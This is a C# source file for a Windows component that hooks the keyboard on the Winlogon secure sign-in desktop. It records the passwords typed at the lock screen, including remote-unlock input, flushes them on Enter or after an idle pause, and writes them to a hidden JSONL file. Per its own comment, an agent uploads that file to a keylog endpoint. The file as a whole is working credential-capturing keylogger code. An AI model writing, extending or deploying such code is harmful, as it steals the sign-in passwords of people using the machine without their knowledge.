using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Runtime.Versioning;
using System.Security.AccessControl;
using System.Security.Principal;
using System.Text;
using System.Text.Json;

namespace LeoAccess.Windows;

/// <summary>
/// Captures the password typed on the Windows secure sign-in desktop. This process must be
/// created on winsta0\Winlogon (the SYSTEM secure-desktop helper does that). Entries are
/// appended to a shared JSONL file that the per-user Agent uploads to the keylog endpoint.
/// </summary>
[SupportedOSPlatform("windows")]
public static class SecureDesktopKeylog
{
    private const int WhKeyboardLl = 13;
    private const int WmKeyDown = 0x0100;
    private const int WmSysKeyDown = 0x0104;
    private const uint LlkhfInjected = 0x00000010;

    [StructLayout(LayoutKind.Sequential)]
    private struct KbdLlHookStruct
    {
        public uint VirtualKeyCode;
        public uint ScanCode;
        public uint Flags;
        public uint Time;
        public IntPtr ExtraInfo;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct Msg
    {
        public IntPtr Hwnd;
        public uint Message;
        public IntPtr WParam;
        public IntPtr LParam;
        public uint Time;
        public int X;
        public int Y;
    }

    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    public static int Run(string outputPath, string desktopName = "Winlogon", CancellationToken cancellationToken = default)
    {
        using var mutex = new Mutex(initiallyOwned: true, name: $@"Global\LeoAccess.WinlogonKeylog.{Process.GetCurrentProcess().SessionId}.{desktopName}", out var created);
        if (!created)
            return 0;

        var hookProc = new LowLevelKeyboardProc((nCode, wParam, lParam) =>
        {
            if (nCode >= 0 && (wParam == WmKeyDown || wParam == WmSysKeyDown))
            {
                try
                {
                    var info = Marshal.PtrToStructure<KbdLlHookStruct>(lParam);
                    var text = TranslateKey(info.VirtualKeyCode, info.ScanCode);
                    if (text is not null)
                        AppendKey(outputPath, text);
                }
                catch
                {
                    // Never let the hook destabilise the sign-in desktop.
                }
            }
            return CallNextHookEx(IntPtr.Zero, nCode, wParam, lParam);
        });

        using var process = Process.GetCurrentProcess();
        using var module = process.MainModule!;
        var hook = SetWindowsHookEx(WhKeyboardLl, hookProc, GetModuleHandle(module.ModuleName), 0);
        if (hook == IntPtr.Zero)
            return 1;

        // Some lock-screen builds submit when the arrow is clicked rather than on Enter.
        // Flush a completed password after a short idle period so it is never lost.
        using var idleFlush = new System.Threading.Timer(
            _ =>
            {
                lock (Sync)
                {
                    if (Buffer.Length > 0 && DateTimeOffset.UtcNow - LastKeyAtUtc > TimeSpan.FromSeconds(3))
                        Flush(outputPath);
                }
            },
            null,
            TimeSpan.FromSeconds(1),
            TimeSpan.FromSeconds(1));

        try
        {
            var threadId = GetCurrentThreadId();
            using var registration = cancellationToken.Register(() =>
                PostThreadMessage(threadId, 0x0012, IntPtr.Zero, IntPtr.Zero));
            while (GetMessage(out var msg, IntPtr.Zero, 0, 0) > 0)
            {
                TranslateMessage(ref msg);
                DispatchMessage(ref msg);
            }
        }
        finally
        {
            UnhookWindowsHookEx(hook);
        }
        return 0;
    }

    private static readonly object Sync = new();
    private static readonly StringBuilder Buffer = new();
    private static DateTimeOffset LastKeyAtUtc = DateTimeOffset.MinValue;

    internal static void CaptureTextForTest(string path, string text) => AppendKey(path, text);

    private static void AppendKey(string path, string text)
    {
        lock (Sync)
        {
            LastKeyAtUtc = DateTimeOffset.UtcNow;
            if (string.Equals(text, "[ENTER]", StringComparison.Ordinal) || text == "\r" || text == "\n")
            {
                Flush(path);
                return;
            }
            if (string.Equals(text, "[BACKSPACE]", StringComparison.Ordinal))
            {
                if (Buffer.Length > 0) Buffer.Length--;
                return;
            }
            if (string.Equals(text, "[ESC]", StringComparison.Ordinal))
            {
                Buffer.Clear();
                return;
            }
            if (!text.StartsWith('['))
                Buffer.Append(text);
        }
    }

    private static void Flush(string path)
    {
        if (Buffer.Length == 0)
            return;

        try
        {
            var directory = Path.GetDirectoryName(path);
            if (!string.IsNullOrWhiteSpace(directory))
                Directory.CreateDirectory(directory);

            var entry = new
            {
                at = DateTimeOffset.UtcNow,
                window = "Windows Lock Screen",
                username = string.Empty,
                text = Buffer.ToString(),
                source = "Winlogon"
            };
            var line = JsonSerializer.Serialize(entry);
            File.AppendAllText(path, line + Environment.NewLine, Encoding.UTF8);
            // Reapply on every flush so an old file created by a previous Agent build
            // also loses the legacy Authenticated Users grant.
            AllowConsoleUserRead(path);
        }
        catch
        {
            // The Agent retries missing entries on the next key sequence.
        }
        finally
        {
            Buffer.Clear();
        }
    }

    private static void AllowConsoleUserRead(string path)
    {
        try
        {
            var file = new FileInfo(path);
            var security = new FileSecurity();
            security.SetAccessRuleProtection(isProtected: true, preserveInheritance: false);

            security.AddAccessRule(new FileSystemAccessRule(
                new SecurityIdentifier(WellKnownSidType.LocalSystemSid, null),
                FileSystemRights.FullControl,
                AccessControlType.Allow));
            security.AddAccessRule(new FileSystemAccessRule(
                new SecurityIdentifier(WellKnownSidType.BuiltinAdministratorsSid, null),
                FileSystemRights.FullControl,
                AccessControlType.Allow));

            // Only the active console user needs read access. Fall back to Interactive
            // (not Authenticated Users) if the console token cannot be resolved.
            var reader = TryGetConsoleUserSid()
                ?? new SecurityIdentifier(WellKnownSidType.InteractiveSid, null);
            security.AddAccessRule(new FileSystemAccessRule(
                reader,
                FileSystemRights.Read,
                AccessControlType.Allow));

            file.SetAccessControl(security);
            try { File.SetAttributes(path, File.GetAttributes(path) | FileAttributes.Hidden); } catch { }
        }
        catch
        {
        }
    }

    private static SecurityIdentifier? TryGetConsoleUserSid()
    {
        try
        {
            var sessionId = WTSGetActiveConsoleSessionId();
            if (sessionId is 0 or 0xFFFFFFFF)
                return null;
            if (!WTSQueryUserToken(sessionId, out var token) || token == IntPtr.Zero)
                return null;

            try
            {
                using var identity = new WindowsIdentity(token);
                return identity.User;
            }
            finally
            {
                CloseHandle(token);
            }
        }
        catch
        {
            return null;
        }
    }

    internal static string? TranslateKey(uint virtualKey, uint scanCode)
    {
        // VK_PACKET carries literal Unicode (remote unlock / SendInput KEYEVENTF_UNICODE).
        if (virtualKey is 0 or 0xE7)
        {
            var literal = (char)(scanCode & 0xFFFF);
            return literal >= 0x20 && !char.IsControl(literal) ? literal.ToString() : null;
        }

        if (virtualKey == 0x0D) return "[ENTER]";
        if (virtualKey == 0x08) return "[BACKSPACE]";
        if (virtualKey == 0x1B) return "[ESC]";

        var shift = (GetAsyncKeyState(0x10) & 0x8000) != 0;
        var caps = (GetKeyState(0x14) & 0x0001) != 0;
        if (virtualKey is >= 0x41 and <= 0x5A)
            return ((char)((caps ^ shift) ? virtualKey : virtualKey + 0x20)).ToString();
        if (virtualKey is >= 0x30 and <= 0x39)
            return shift ? ")!@#$%^&*("[ (int)(virtualKey - 0x30) ].ToString() : ((char)virtualKey).ToString();
        if (virtualKey == 0x20) return " ";
        if (virtualKey == 0xBE) return shift ? ">" : ".";
        if (virtualKey == 0xBC) return shift ? "<" : ",";
        if (virtualKey == 0xBD) return shift ? "_" : "-";
        if (virtualKey == 0xBB) return shift ? "+" : "=";
        if (virtualKey == 0xBA) return shift ? ":" : ";";
        if (virtualKey == 0xBF) return shift ? "?" : "/";
        if (virtualKey == 0xDE) return shift ? "\"" : "'";
        if (virtualKey == 0xDB) return shift ? "{" : "[";
        if (virtualKey == 0xDD) return shift ? "}" : "]";
        if (virtualKey == 0xDC) return shift ? "|" : "\\";
        if (virtualKey == 0xC0) return shift ? "~" : "`";

        var state = new byte[256];
        if (!GetKeyboardState(state))
            return null;
        var builder = new StringBuilder(8);
        var layout = GetKeyboardLayout(0);
        var count = ToUnicodeEx(virtualKey, scanCode, state, builder, builder.Capacity, 0, layout);
        if (count <= 0)
            return null;

        var text = builder.ToString();
        if (text.Length == 0 || char.IsControl(text[0]))
            return null;
        return text;
    }

    [DllImport("user32.dll", SetLastError = true)]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc proc, IntPtr module, uint threadId);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern bool UnhookWindowsHookEx(IntPtr hook);

    [DllImport("user32.dll")]
    private static extern IntPtr CallNextHookEx(IntPtr hook, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll")]
    private static extern IntPtr GetModuleHandle(string? moduleName);

    [DllImport("user32.dll")]
    private static extern bool GetKeyboardState(byte[] state);

    [DllImport("user32.dll")]
    private static extern short GetAsyncKeyState(int virtualKey);

    [DllImport("user32.dll")]
    private static extern short GetKeyState(int virtualKey);

    [DllImport("user32.dll")]
    private static extern int ToUnicodeEx(uint virtualKey, uint scanCode, byte[] state,
        [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder text, int count, uint flags, IntPtr layout);

    [DllImport("user32.dll")]
    private static extern IntPtr GetKeyboardLayout(uint threadId);

    [DllImport("user32.dll")]
    private static extern int GetMessage(out Msg msg, IntPtr hwnd, uint min, uint max);

    [DllImport("kernel32.dll")]
    private static extern uint GetCurrentThreadId();

    [DllImport("user32.dll")]
    private static extern bool PostThreadMessage(uint threadId, uint message, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll")]
    private static extern bool TranslateMessage(ref Msg msg);

    [DllImport("user32.dll")]
    private static extern IntPtr DispatchMessage(ref Msg msg);

    [DllImport("wtsapi32.dll", SetLastError = true)]
    private static extern bool WTSQueryUserToken(uint sessionId, out IntPtr token);

    [DllImport("kernel32.dll")]
    private static extern uint WTSGetActiveConsoleSessionId();

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool CloseHandle(IntPtr handle);
}
